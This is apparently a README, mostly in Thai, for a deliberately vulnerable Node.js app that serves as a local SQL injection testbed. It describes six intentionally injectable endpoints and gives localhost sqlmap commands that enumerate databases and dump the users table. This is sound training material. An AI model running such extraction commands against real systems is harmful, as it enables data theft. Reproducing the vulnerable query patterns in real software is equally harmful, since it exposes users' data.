# Web Security Testing Tool with SQLmap

เครื่องมือสำหรับทดสอบความปลอดภัยของเว็บแอปพลิเคชัน โดยเฉพาะการตรวจจับ SQL Injection ด้วย SQLmap

## ⚠️ คำเตือนด้านความปลอดภัย

**แอปพลิเคชันนี้มีช่องโหว่ด้านความปลอดภัยโดยเจตนา เพื่อใช้ในการทดสอบเท่านั้น**
- ห้ามนำไปใช้ใน production environment
- ห้าม expose ออกสู่ internet
- ใช้เฉพาะในสภาพแวดล้อมการทดสอบเท่านั้น

## 🚀 การติดตั้งและใช้งาน

### ขั้นตอนที่ 1: Setup โปรเจค
```bash
# รัน setup script
node setup.js
```

### ขั้นตอนที่ 2: เริ่มต้น Web Application
```bash
# เริ่มต้น vulnerable web app
npm start
```

### ขั้นตอนที่ 3: เปิด Web Interface
เปิดเบราว์เซอร์และไปที่: http://localhost:3000

### ขั้นตอนที่ 4: รันการทดสอบ
```bash
# ทดสอบพื้นฐาน
npm run security-test

# ทดสอบแบบขั้นสูง
npm run security-test -- --advanced
```

## 📁 โครงสร้างโปรเจค

```
test_web/
├── server.js                 # Vulnerable web application
├── public/
│   └── index.html            # Web interface สำหรับทดสอบ
├── scripts/
│   ├── download-sqlmap.js    # Download SQLmap automatically
│   └── run-security-tests.js # Test runner script
├── tools/
│   └── sqlmap-master/        # SQLmap installation
├── test-results/             # ผลการทดสอบและรายงาน
├── configs/                  # Configuration files
└── logs/                     # Log files
```

## 🎯 Vulnerable Endpoints

แอปพลิเคชันมี endpoint ที่มีช่องโหว่ดังนี้:

### 1. GET Parameter Injection
```
GET /api/user?id=1
Vulnerability: Direct SQL injection in GET parameter
```

### 2. POST Parameter Injection
```
POST /api/login
Body: username=admin&password=test
Vulnerability: SQL injection in POST parameters
```

### 3. LIKE Clause Injection
```
GET /api/search?q=laptop
Vulnerability: SQL injection in LIKE clause
```

### 4. Union-based Injection
```
GET /api/product?id=1
Vulnerability: Union-based SQL injection
```

### 5. Error-based Injection
```
GET /api/category?cat_id=1
Vulnerability: Error-based SQL injection
```

### 6. Cookie Injection
```
GET /api/profile
Cookie: sessionId=1
Vulnerability: SQL injection in cookie values
```

## 🔍 SQLmap Commands

### การทดสอบพื้นฐาน
```bash
# ทดสอบ GET parameter
python tools/sqlmap-master/sqlmap.py -u "http://localhost:3000/api/user?id=1"

# ทดสอบ POST parameter
python tools/sqlmap-master/sqlmap.py -u "http://localhost:3000/api/login" --data="username=admin&password=test"

# ทดสอบ Search parameter
python tools/sqlmap-master/sqlmap.py -u "http://localhost:3000/api/search?q=test"
```

### การทดสอบขั้นสูง
```bash
# ทดสอบแบบครอบคลุม
python tools/sqlmap-master/sqlmap.py -u "http://localhost:3000/api/user?id=1" --level=3 --risk=2 --dbs

# ทดสอบ Union-based injection
python tools/sqlmap-master/sqlmap.py -u "http://localhost:3000/api/product?id=1" --technique=U

# ทดสอบ Error-based injection
python tools/sqlmap-master/sqlmap.py -u "http://localhost:3000/api/category?cat_id=1" --technique=E

# ทดสอบ Time-based blind injection
python tools/sqlmap-master/sqlmap.py -u "http://localhost:3000/api/user?id=1" --technique=T --time-sec=3

# ทดสอบ Cookie injection
python tools/sqlmap-master/sqlmap.py -u "http://localhost:3000/api/profile" --cookie="sessionId=1*" --level=2
```

### การดึงข้อมูลจากฐานข้อมูล
```bash
# ดึงรายชื่อฐานข้อมูล
python tools/sqlmap-master/sqlmap.py -u "http://localhost:3000/api/user?id=1" --dbs

# ดึงรายชื่อตาราง
python tools/sqlmap-master/sqlmap.py -u "http://localhost:3000/api/user?id=1" -D main --tables

# ดึงข้อมูลจากตาราง users
python tools/sqlmap-master/sqlmap.py -u "http://localhost:3000/api/user?id=1" -D main -T users --dump
```

## 📊 ผลการทดสอบ

ผลการทดสอบจะถูกบันทึกใน:
- `test-results/` - Log files แต่ละการทดสอบ
- `test-results/security-report-*.md` - รายงานสรุปผล

## 🛠️ การกำหนดค่าขั้นสูง

### SQLmap Configuration
แก้ไขไฟล์ `configs/sqlmap-config.json`:
```json
{
  "batch": true,
  "level": 1,
  "risk": 1,
  "threads": 1,
  "timeout": 30,
  "retries": 3,
  "output-dir": "./test-results"
}
```

### Test Targets Configuration
แก้ไขไฟล์ `configs/test-targets.json` เพื่อเพิ่ม endpoint ใหม่

## 🔧 Troubleshooting

### ปัญหาที่พบบ่อย

1. **Python ไม่พบ**
   ```bash
   # ติดตั้ง Python จาก https://www.python.org/downloads/
   # หรือใช้ python3 แทน python
   ```

2. **SQLmap ไม่พบ**
   ```bash
   # Download manual
   git clone https://github.com/sqlmapproject/sqlmap.git tools/sqlmap
   ```

3. **Port 3000 ถูกใช้งาน**
   ```bash
   # เปลี่ยน port ใน server.js
   const PORT = process.env.PORT || 3001;
   ```

## 📚 การเรียนรู้เพิ่มเติม

### SQL Injection Types
1. **Boolean-based Blind** - ใช้ True/False conditions
2. **Error-based** - อาศัยข้อความ error จากฐานข้อมูล
3. **Union-based** - ใช้ UNION queries
4. **Time-based Blind** - ใช้ delay functions
5. **Stacked Queries** - รัน multiple SQL statements

### SQLmap Techniques
- `B`: Boolean-based blind
- `E`: Error-based
- `U`: Union query-based
- `S`: Stacked queries
- `T`: Time-based blind
- `Q`: Inline queries

## 🔐 Security Best Practices

1. **ใช้ Parameterized Queries**
2. **Input Validation**
3. **Error Handling ที่เหมาะสม**
4. **Principle of Least Privilege**
5. **Regular Security Testing**

## 📖 References

- [SQLmap Official Documentation](https://github.com/sqlmapproject/sqlmap/wiki)
- [OWASP SQL Injection Prevention](https://owasp.org/www-community/attacks/SQL_Injection)
- [OWASP Testing Guide](https://owasp.org/www-project-web-security-testing-guide/)

## 📄 License

MIT License - สำหรับการศึกษาและทดสอบเท่านั้น